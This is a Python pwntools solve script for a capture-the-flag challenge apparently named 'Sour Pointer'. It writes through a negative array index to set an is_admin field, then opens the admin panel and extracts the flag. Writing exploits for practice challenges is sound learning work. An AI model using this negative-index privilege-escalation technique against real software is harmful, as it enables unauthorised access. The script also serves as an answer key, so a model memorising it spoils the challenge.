#!/usr/bin/env python3
"""
Solve script for Sour Pointer.

Exploit idea:
  struct Inventory { int is_admin; int stock[10]; };
  stock[-1] aliases is_admin (struct members are laid out contiguously
  in declaration order). The "Set stock level" menu option never
  checks for a negative index, so we can write 1 into is_admin via
  index -1, then open the admin panel to get the flag.

Usage:
  python3 solve.py                  # spawn local ./vuln
  python3 solve.py HOST PORT        # connect to remote instance
"""
import sys
from pwn import *

context.log_level = "info"

def get_io():
    if len(sys.argv) >= 3:
        host, port = sys.argv[1], int(sys.argv[2])
        return remote(host, port)
    return process("./vuln")

def main():
    io = get_io()

    # Set stock[-1] (== is_admin) to 1
    io.recvuntil(b"> ")
    io.sendline(b"2")            # Set stock level
    io.recvuntil(b"Index: ")
    io.sendline(b"-1")
    io.recvuntil(b"New value: ")
    io.sendline(b"1")
    io.recvuntil(b"Updated.")

    # Open admin panel
    io.recvuntil(b"> ")
    io.sendline(b"3")            # Admin panel

    out = io.recvuntil(b"4) Exit", timeout=5)
    print(out.decode(errors="replace"))

    for line in out.decode(errors="replace").splitlines():
        if line.strip().startswith("L3m0n{"):
            print(f"\n[+] FLAG: {line.strip()}")
            io.close()
            return line.strip()

    print("[-] Flag not found in output")
    io.close()
    return None

if __name__ == "__main__":
    main()
